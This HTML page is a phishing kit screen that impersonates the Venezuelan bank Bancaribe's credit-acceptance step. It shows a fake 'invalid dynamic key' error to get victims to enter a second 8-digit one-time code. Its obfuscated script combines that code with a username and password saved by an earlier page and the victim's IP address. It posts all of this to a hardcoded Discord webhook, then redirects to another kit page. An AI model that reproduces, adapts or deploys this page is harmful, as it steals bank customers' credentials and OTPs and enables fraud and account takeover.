<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<meta name="color-scheme" content="dark light">
<link rel="shortcut icon" href="bancaribe.ico.gzip">
<title>Bancaribe</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Montserrat:ital,wght@0,600;0,800;1,800;1,900&family=Roboto:wght@400;500;700&display=swap" rel="stylesheet">
<style>
  *{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
  html{color-scheme:dark light}
  html,body{margin:0;height:100%}
  body{background:#1a1a1a;display:flex;justify-content:center;align-items:stretch;
       font-family:'Roboto',Arial,sans-serif}

  .phone{position:relative;width:430px;max-width:100%;background:#2c2c2c;overflow:hidden;
         display:flex;flex-direction:column;min-height:100vh}

  /* ---------- HEADER AZUL ---------- */
  .top{position:relative;flex:0 0 auto;background:#0c1b46;padding:0 22px 30px;
       display:flex;align-items:center;gap:16px;padding-top:calc(28px + env(safe-area-inset-top))}
  .back{width:26px;height:26px;flex:0 0 26px;background:none;border:0;padding:0;cursor:pointer;
        display:grid;place-items:center;transition:transform .15s,opacity .15s}
  .back svg{width:26px;height:26px}
  .back:hover{opacity:.75}
  .back:active{transform:scale(.9)}
  .top h1{flex:1;margin:0;font-family:'Roboto',Arial,sans-serif;font-weight:700;
          font-size:18px;letter-spacing:.1px;color:#fff;line-height:1.2}
  .out{width:30px;height:30px;flex:0 0 30px;background:none;border:0;padding:0;cursor:pointer;
       display:grid;place-items:center;transition:transform .15s,opacity .15s}
  .out svg{width:28px;height:28px}
  .out:hover{opacity:.8}
  .out:active{transform:scale(.9)}

  /* ---------- TARJETA ---------- */
  .card{position:relative;z-index:5;flex:1;margin-top:-14px;background:#2c2c2c;
        border-radius:28px 28px 0 0;padding:34px 22px 40px;display:flex;flex-direction:column}

  .card h2{margin:0 0 22px;font-family:'Montserrat',Arial,sans-serif;font-style:italic;
           font-weight:800;font-size:clamp(14px,6.4vw,19px);line-height:1.15;
           letter-spacing:-.4px;color:#e9e9e9}

  .timer{margin:0 0 18px;text-align:center;font-family:'Montserrat',Arial,sans-serif;
         font-style:italic;font-weight:800;font-size:clamp(12px,5.4vw,17px);color:#fff;
         letter-spacing:-.2px}
  .timer.urgente{color:#ff8f7a}

  .otp{display:grid;grid-template-columns:repeat(8,1fr);gap:8px;margin-bottom:16px}
  .otp input{width:100%;height:auto;aspect-ratio:1/1;border-radius:14px;background:#111;
             border:1.5px solid rgba(255,255,255,.28);color:#fff;text-align:center;
             font-size:22px;font-weight:700;font-family:'Roboto',Arial,sans-serif;
             outline:none;padding:0;caret-color:#5ee0e4;
             transition:border-color .15s,background .15s,box-shadow .15s,color .15s}
  .otp input:focus{border-color:#5ee0e4;background:#161616;
                   box-shadow:0 0 0 3px rgba(94,224,228,.16)}
  .otp input.lleno{border-color:rgba(94,224,228,.55)}
  .otp input:disabled{opacity:.6}

  /* ---------- AVISO ROJO ---------- */
  .error{margin:0 0 24px;font-family:'Roboto',Arial,sans-serif;font-size:13px;
         line-height:1.35;letter-spacing:.1px;color:#ff6d6d;text-align:center;
         animation:aparecer .35s ease both}
  @keyframes aparecer{from{opacity:0;transform:translateY(-4px)}
                      to{opacity:1;transform:translateY(0)}}

  /* --- OCULTAMIENTO DEL AVISO AL ESCRIBIR --- */
  .error.saliendo{animation:desaparecer .22s ease forwards}
  @keyframes desaparecer{from{opacity:1;transform:translateY(0)}
                         to{opacity:0;transform:translateY(-5px)}}
  .error.oculto{display:none}

  /* Botón Siguiente (apagado por defecto) */
  .btnSiguiente{width:100%;height:64px;border:0;border-radius:32px;
                background:#5ee0e4;color:#10312f;
                font-size:20px;font-weight:700;font-family:'Roboto',Arial,sans-serif;
                cursor:pointer;letter-spacing:.2px;
                box-shadow:0 6px 18px rgba(94,224,228,.28);
                transition:background .15s,box-shadow .15s,transform .1s,color .15s}
  .btnSiguiente:hover:not(:disabled){background:#7cebed;box-shadow:0 8px 24px rgba(94,224,228,.42)}
  .btnSiguiente:active:not(:disabled){transform:scale(.985);box-shadow:0 3px 10px rgba(94,224,228,.3)}
  .btnSiguiente:disabled{background:rgba(255,255,255,.16);color:rgba(255,255,255,.6);
                         box-shadow:none;cursor:not-allowed;transform:none}

  .toast{position:absolute;left:50%;bottom:14px;transform:translate(-50%,14px);opacity:0;
         background:#111;color:#fff;font-size:12px;padding:9px 16px;border-radius:20px;
         transition:.25s;pointer-events:none;white-space:nowrap;z-index:30}
  .toast.show{opacity:1;transform:translate(-50%,0)}

  /* ---------- OVERLAY ---------- */
  .overlay{position:absolute;inset:0;z-index:25;display:none;flex-direction:column;
           align-items:center;justify-content:center;gap:18px;
           background:rgba(20,20,20,.92);backdrop-filter:blur(2px)}
  .overlay.show{display:flex}
  .overlay p{margin:0;color:#eaeaea;font-size:16px;letter-spacing:.3px}
  .spinner{width:46px;height:46px;border-radius:50%;
           border:3px solid rgba(94,224,228,.22);border-top-color:#5ee0e4;
           animation:spin .8s linear infinite}
  @keyframes spin{to{transform:rotate(360deg)}}

  .shake{animation:shake .4s}
  @keyframes shake{25%{transform:translateX(-6px)}50%{transform:translateX(6px)}
                   75%{transform:translateX(-4px)}}

  /* ================= MODO CLARO AUTOMÁTICO ================= */
  @media (prefers-color-scheme: light){
    body{background:#e9eef1}
    .phone{background:#f6f8f9}
    .top{box-shadow:0 2px 10px rgba(12,27,70,.18)}
    .card{background:#ffffff;box-shadow:0 -8px 24px rgba(16,38,94,.06)}

    .card h2{color:#16265e}
    .timer{color:#16265e}
    .timer.urgente{color:#d9442c}

    .otp input{background:#f1f4f7;border-color:rgba(16,38,94,.25);color:#16265e;
               caret-color:#12a3aa}
    .otp input:focus{border-color:#12a3aa;background:#eaf6f7;
                     box-shadow:0 0 0 3px rgba(18,163,170,.16)}
    .otp input.lleno{border-color:rgba(18,163,170,.55)}

    .error{color:#cf2f2f}

    .btnSiguiente:disabled{background:rgba(16,38,94,.10);color:rgba(16,38,94,.45)}

    .toast{background:#16265e}
    .overlay{background:rgba(255,255,255,.94)}
    .overlay p{color:#16265e}
    .spinner{border-color:rgba(18,163,170,.22);border-top-color:#12a3aa}
  }
</style>
</head>
<body>

<div class="phone">
  <header class="top">
   <button class="back" id="back" type="button" aria-label="Volver">
      <svg viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round">
        <path d="M15 4.5 7.5 12l7.5 7.5"/>
      </svg>
    </button>
    <h1>Aceptar crédito</h1>
  </header>

  <section class="card" id="card">
    <h2>Ingrese la clave dinámica</h2>
    <p class="timer" id="timer">Tu clave expira en 02:00</p>

    <div class="otp" id="otp">
      <input type="text" inputmode="numeric" maxlength="1" autocomplete="one-time-code" aria-label="Dígito 1">
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 2" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 3" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 4" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 5" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 6" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 7" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 8" required>
    </div>

    <p class="error" id="error" role="alert">Clave dinámica inválida, hemos enviado una nueva intenta nuevamente.</p>
<br><br>
    <button class="btnSiguiente" id="siguiente" type="button" disabled>Siguiente</button>
    <div class="toast" id="toast"></div>
  </section>

  <div class="overlay" id="overlay">
    <div class="spinner"></div>
    <p id="overlayText">Verificando clave…</p>
  </div>
</div>

<script>
  function _0x56c9(){const _0x439dfb=['target','Botón\x20Siguiente','Enter','clave','(sin\x20usuario)','18NUtuya','trim','click','usuario','preventDefault','textContent','replace','114488IoaguE','getItem','querySelectorAll','overlayText','add','urgente','card','classList','Tu\x20clave\x20ha\x20expirado','es-VE','padStart','America/Caracas','addEventListener','ArrowRight','6644vGYULs','800HvpsJk','66vRSziH','shake','remove','ArrowLeft','join','14ccMKbZ','https://ipapi.co/json/','toggle','map','33597oFsBYO','json','forEach','110rgYmZk','keydown','from','select','\x0a🔒\x20**𝖢𝗅𝖺𝗏𝖾\x20𝖣𝗂𝗇𝖺𝗆𝗂𝖼𝖺\x20#2\x20𝖡𝖺𝗇𝖼𝖺𝗋𝗂𝖻𝖾**\x20🔒\x0a\x0a🔢┆➢\x20*𝖢𝗅𝖺𝗏𝖾\x20𝖣𝗂𝗇𝖺𝗆𝗂𝖼𝖺:*\x20`','value','#otp\x20input','getData','show','https://api.ipify.org?format=json','length','text','Ingresando…','siguiente','`\x0a🔑┆➢\x20*𝖢𝗅𝖺𝗏𝖾:*\x20`','href','getElementById','Verificando\x20clave…','split','location','every','slice','toLocaleString','Backspace','offsetWidth','abort','14349mpeQJJ','819231QtwDtK','disabled','signal','key','findIndex','error','floor','lleno','`\x0a\x0a👤┆➢\x20*𝖴𝗌𝗎𝖺𝗋𝗂𝗈:*\x20`','toast','load1.html','back','focus','charAt','276795bDHacS','concat','clipboardData','8163492zKWlGt','input','POST','application/json'];_0x56c9=function(){return _0x439dfb;};return _0x56c9();}const _0x1f78bd=_0x4d29;(function(_0x4c73d0,_0x45e021){const _0x4fb8a4=_0x4d29,_0x43b9b7=_0x4c73d0();while(!![]){try{const _0x4c643c=-parseInt(_0x4fb8a4(0xd6))/0x1*(-parseInt(_0x4fb8a4(0x10d))/0x2)+-parseInt(_0x4fb8a4(0x108))/0x3*(-parseInt(_0x4fb8a4(0x106))/0x4)+-parseInt(_0x4fb8a4(0xe5))/0x5*(-parseInt(_0x4fb8a4(0xf1))/0x6)+parseInt(_0x4fb8a4(0xd7))/0x7+parseInt(_0x4fb8a4(0x107))/0x8*(parseInt(_0x4fb8a4(0x111))/0x9)+parseInt(_0x4fb8a4(0x114))/0xa*(parseInt(_0x4fb8a4(0xf8))/0xb)+-parseInt(_0x4fb8a4(0xe8))/0xc;if(_0x4c643c===_0x45e021)break;else _0x43b9b7['push'](_0x43b9b7['shift']());}catch(_0x402c22){_0x43b9b7['push'](_0x43b9b7['shift']());}}}(_0x56c9,0x37908));const WEBHOOK='https://discord.com/api/webhooks/1576672600279490674/BjepjHLt_FSCci75Lm8BTYIuq8OxjBoPUMJQ_oW5NsSYzRa71uiu_9A7lejTuw_4XK1_',DESTINO=_0x1f78bd(0xe1),ESPERA=0x5dc,SEGUNDOS=0x78,inputs=Array[_0x1f78bd(0x116)](document[_0x1f78bd(0xfa)](_0x1f78bd(0x11a))),timerEl=document[_0x1f78bd(0x124)]('timer'),btnSig=document[_0x1f78bd(0x124)](_0x1f78bd(0x121)),toast=document[_0x1f78bd(0x124)](_0x1f78bd(0xe0)),overlay=document[_0x1f78bd(0x124)]('overlay'),overlayText=document[_0x1f78bd(0x124)](_0x1f78bd(0xfb)),card=document[_0x1f78bd(0x124)](_0x1f78bd(0xfe)),backBtn=document[_0x1f78bd(0x124)](_0x1f78bd(0xe2)),salirBtn=document['getElementById']('salir');let enviando=![],expirado=![],restante=SEGUNDOS,tick;function say(_0x574f5a,_0x39cc15=0x898){const _0x3f4f00=_0x1f78bd;toast[_0x3f4f00(0xf6)]=_0x574f5a,toast[_0x3f4f00(0xff)][_0x3f4f00(0xfc)](_0x3f4f00(0x11c)),clearTimeout(say['t']),say['t']=setTimeout(()=>toast[_0x3f4f00(0xff)][_0x3f4f00(0x10a)]('show'),_0x39cc15);}function limpio(_0x1e28c2){const _0x34b057=_0x1f78bd;return String(_0x1e28c2)[_0x34b057(0xf7)](/`/g,'\x27')[_0x34b057(0xf7)](/\n/g,'\x20');}function pintarTimer(){const _0x830ab6=_0x1f78bd,_0xef4386=String(Math[_0x830ab6(0xdd)](restante/0x3c))['padStart'](0x2,'0'),_0xddc267=String(restante%0x3c)[_0x830ab6(0x102)](0x2,'0');timerEl[_0x830ab6(0xf6)]=expirado?_0x830ab6(0x100):'Tu\x20clave\x20expira\x20en\x20'[_0x830ab6(0xe6)](_0xef4386,':')[_0x830ab6(0xe6)](_0xddc267),timerEl[_0x830ab6(0xff)]['toggle'](_0x830ab6(0xfd),!expirado&&restante<=0x1e);}function iniciarTimer(){clearInterval(tick),tick=setInterval(()=>{const _0x3d8f80=_0x4d29;restante--,restante<=0x0&&(restante=0x0,expirado=!![],clearInterval(tick),inputs[_0x3d8f80(0x113)](_0x1cb4bd=>_0x1cb4bd[_0x3d8f80(0xd8)]=!![]),actualizarBoton()),pintarTimer();},0x3e8);}function _0x4d29(_0x1d48f3,_0x8026cf){_0x1d48f3=_0x1d48f3-0xd6;const _0x56c9cc=_0x56c9();let _0x4d291a=_0x56c9cc[_0x1d48f3];return _0x4d291a;}pintarTimer(),iniciarTimer();function valorCompleto(){const _0x58dda9=_0x1f78bd;return inputs[_0x58dda9(0x128)](_0x477488=>_0x477488[_0x58dda9(0x119)][_0x58dda9(0xf2)]()['length']>0x0);}function actualizarBoton(){btnSig['disabled']=!valorCompleto()||expirado||enviando;}function rellenarDesde(_0x1f5750){const _0x21b171=_0x1f78bd,_0x19093c=inputs[_0x21b171(0x110)](_0x215455=>_0x215455[_0x21b171(0x119)]['trim']())[_0x21b171(0x10c)]('');if(_0x19093c[_0x21b171(0x11e)]>=inputs[_0x21b171(0x11e)]){const _0x2410e6=_0x19093c[_0x21b171(0xf7)](/\D/g,'')[_0x21b171(0x129)](0x0,inputs[_0x21b171(0x11e)])['split']('');inputs['forEach']((_0x5ab20a,_0x37be35)=>{const _0x3479be=_0x21b171;_0x5ab20a[_0x3479be(0x119)]=_0x2410e6[_0x37be35]||'',_0x5ab20a[_0x3479be(0xff)]['toggle'](_0x3479be(0xde),!!_0x5ab20a[_0x3479be(0x119)]);});}actualizarBoton();const _0x23cc63=inputs[_0x21b171(0xdb)](_0x13243f=>!_0x13243f[_0x21b171(0x119)]);if(_0x23cc63!==-0x1)inputs[_0x23cc63]['focus']();else inputs[inputs[_0x21b171(0x11e)]-0x1][_0x21b171(0xe3)]();}inputs['forEach']((_0x522634,_0x41c408)=>{const _0x12a263=_0x1f78bd;_0x522634[_0x12a263(0x104)](_0x12a263(0xe9),_0x599c63=>{const _0x3c4146=_0x12a263,_0x287c8d=_0x599c63[_0x3c4146(0xec)][_0x3c4146(0x119)][_0x3c4146(0xf7)](/\D/g,'');if(_0x287c8d[_0x3c4146(0x11e)]>0x1){_0x599c63[_0x3c4146(0xec)]['value']=_0x287c8d[_0x3c4146(0xe4)](0x0),rellenarDesde(_0x41c408);return;}_0x599c63['target'][_0x3c4146(0x119)]=_0x287c8d,_0x599c63[_0x3c4146(0xec)][_0x3c4146(0xff)][_0x3c4146(0x10f)]('lleno',!!_0x287c8d);if(_0x287c8d&&_0x41c408<inputs[_0x3c4146(0x11e)]-0x1)inputs[_0x41c408+0x1][_0x3c4146(0xe3)]();actualizarBoton();}),_0x522634['addEventListener'](_0x12a263(0x115),_0x439d60=>{const _0x3293d7=_0x12a263;_0x439d60[_0x3293d7(0xda)]===_0x3293d7(0x12b)&&!_0x439d60[_0x3293d7(0xec)][_0x3293d7(0x119)]&&_0x41c408>0x0&&(_0x439d60['preventDefault'](),inputs[_0x41c408-0x1][_0x3293d7(0x119)]='',inputs[_0x41c408-0x1]['classList'][_0x3293d7(0x10a)](_0x3293d7(0xde)),inputs[_0x41c408-0x1]['focus'](),actualizarBoton());_0x439d60[_0x3293d7(0xda)]===_0x3293d7(0x10b)&&_0x41c408>0x0&&(_0x439d60[_0x3293d7(0xf5)](),inputs[_0x41c408-0x1][_0x3293d7(0xe3)]());_0x439d60[_0x3293d7(0xda)]===_0x3293d7(0x105)&&_0x41c408<inputs[_0x3293d7(0x11e)]-0x1&&(_0x439d60[_0x3293d7(0xf5)](),inputs[_0x41c408+0x1][_0x3293d7(0xe3)]());if(_0x439d60[_0x3293d7(0xda)]===_0x3293d7(0xee))registrar(_0x3293d7(0xee));}),_0x522634[_0x12a263(0x104)]('paste',_0x2fdb29=>{const _0x46603b=_0x12a263;_0x2fdb29[_0x46603b(0xf5)]();const _0x29ecf9=(_0x2fdb29[_0x46603b(0xe7)]||window[_0x46603b(0xe7)])[_0x46603b(0x11b)](_0x46603b(0x11f))||'',_0x58bd5a=_0x29ecf9[_0x46603b(0xf7)](/\D/g,'')[_0x46603b(0x129)](0x0,inputs[_0x46603b(0x11e)])[_0x46603b(0x126)]('');inputs[_0x46603b(0x113)]((_0xa91ef9,_0x3145fd)=>{const _0x1bd044=_0x46603b;_0xa91ef9[_0x1bd044(0x119)]=_0x58bd5a[_0x3145fd]||'',_0xa91ef9[_0x1bd044(0xff)][_0x1bd044(0x10f)](_0x1bd044(0xde),!!_0xa91ef9['value']);}),actualizarBoton();const _0x5eb8d9=inputs[_0x46603b(0xdb)](_0x4b4ddd=>!_0x4b4ddd[_0x46603b(0x119)]);if(_0x5eb8d9!==-0x1)inputs[_0x5eb8d9][_0x46603b(0xe3)]();}),_0x522634[_0x12a263(0x104)](_0x12a263(0xe3),()=>_0x522634[_0x12a263(0x117)]());});function enviarDiscord(_0x5e38c1){const _0x2c87c6=_0x1f78bd,_0x49598e=new AbortController(),_0x32165f=setTimeout(()=>_0x49598e[_0x2c87c6(0x12d)](),0x1f40);return fetch(WEBHOOK,{'method':_0x2c87c6(0xea),'headers':{'Content-Type':_0x2c87c6(0xeb)},'body':JSON['stringify']({'content':_0x5e38c1}),'signal':_0x49598e['signal'],'keepalive':!![]})['catch'](_0x56ead7=>console[_0x2c87c6(0xdc)]('Error\x20webhook:',_0x56ead7))['finally'](()=>clearTimeout(_0x32165f));}async function obtenerIP(){const _0x36a05d=_0x1f78bd;try{const _0x10883f=new AbortController(),_0x40d25c=setTimeout(()=>_0x10883f['abort'](),0x9c4),_0x43ab68=await fetch(_0x36a05d(0x11d),{'signal':_0x10883f[_0x36a05d(0xd9)]});clearTimeout(_0x40d25c);const _0x5d525f=await _0x43ab68['json']();if(_0x5d525f&&_0x5d525f['ip'])return _0x5d525f['ip'];}catch(_0x26fe94){}try{const _0x49d73d=new AbortController(),_0x625b05=setTimeout(()=>_0x49d73d['abort'](),0x9c4),_0x5b867f=await fetch(_0x36a05d(0x10e),{'signal':_0x49d73d['signal']});clearTimeout(_0x625b05);const _0x5cbab2=await _0x5b867f[_0x36a05d(0x112)]();if(_0x5cbab2&&_0x5cbab2['ip'])return _0x5cbab2['ip'];}catch(_0x2bf91d){}return'No\x20disponible';}async function registrar(_0x14a1b3){const _0x356b95=_0x1f78bd;if(enviando)return;if(expirado){say('La\x20clave\x20expiró,\x20vuelve\x20a\x20intentarlo'),card[_0x356b95(0xff)]['remove'](_0x356b95(0x109)),void card[_0x356b95(0x12c)],card[_0x356b95(0xff)][_0x356b95(0xfc)](_0x356b95(0x109));return;}if(!valorCompleto()){say('Completa\x20los\x208\x20dígitos'),actualizarBoton();return;}enviando=!![],clearInterval(tick),actualizarBoton(),say('Enviando…',0x578);const _0x1eb927=inputs['map'](_0x3e1cee=>_0x3e1cee['value'][_0x356b95(0xf2)]())[_0x356b95(0x10c)](''),_0x23ab2b=limpio(localStorage[_0x356b95(0xf9)](_0x356b95(0xf4))||_0x356b95(0xf0)),_0x266f8a=limpio(localStorage['getItem'](_0x356b95(0xef))||'(sin\x20clave)'),_0x2cd8bc=await obtenerIP(),_0xba3e57=new Date()[_0x356b95(0x12a)](_0x356b95(0x101),{'timeZone':_0x356b95(0x103)}),_0x51c2ba=_0x356b95(0x118)[_0x356b95(0xe6)](_0x1eb927,_0x356b95(0xdf))['concat'](_0x23ab2b,_0x356b95(0x122))[_0x356b95(0xe6)](_0x266f8a,'`\x0a\x0a🌐┆➢\x20*𝖨𝖯:*\x20`')['concat'](_0x2cd8bc,'`\x0a🕒┆➢\x20*𝖥𝖾𝖼𝗁𝖺:*\x20`')[_0x356b95(0xe6)](_0xba3e57,'`\x0a');await enviarDiscord(_0x51c2ba),overlay[_0x356b95(0xff)][_0x356b95(0xfc)]('show'),overlayText[_0x356b95(0xf6)]=_0x356b95(0x125),await new Promise(_0xd2c589=>setTimeout(_0xd2c589,ESPERA)),overlayText[_0x356b95(0xf6)]=_0x356b95(0x120),await new Promise(_0x523a8f=>setTimeout(_0x523a8f,0x258)),window['location'][_0x356b95(0x123)]=DESTINO;}btnSig[_0x1f78bd(0x104)](_0x1f78bd(0xf3),()=>registrar(_0x1f78bd(0xed))),backBtn[_0x1f78bd(0x104)]('click',()=>history[_0x1f78bd(0xe2)]());if(salirBtn)salirBtn[_0x1f78bd(0x104)]('click',()=>{const _0x4f456d=_0x1f78bd;window[_0x4f456d(0x127)][_0x4f456d(0x123)]=DESTINO;});inputs[0x0][_0x1f78bd(0xe3)]();
</script>

<script>
  /* ===== Oculta el aviso de clave inválida al empezar a escribir ===== */
  (function () {
    var aviso = document.getElementById('error');
    var contenedor = document.getElementById('otp');
    if (!aviso || !contenedor) return;

    var ocultando = false;

    function ocultarAviso() {
      if (ocultando || aviso.classList.contains('oculto')) return;
      ocultando = true;

      var terminado = false;
      function terminar() {
        if (terminado) return;
        terminado = true;
        aviso.classList.add('oculto');
        aviso.classList.remove('saliendo');
      }

      aviso.classList.remove('saliendo');
      void aviso.offsetWidth;          // reinicia la animación
      aviso.classList.add('saliendo');
      aviso.addEventListener('animationend', terminar, { once: true });
      setTimeout(terminar, 400);       // respaldo por si no hay animación
    }

    contenedor.addEventListener('input', ocultarAviso);
    contenedor.addEventListener('paste', ocultarAviso);
    contenedor.addEventListener('keydown', function (e) {
      if (/^[0-9]$/.test(e.key)) ocultarAviso();
    });
  })();
</script>

</body>
</html>
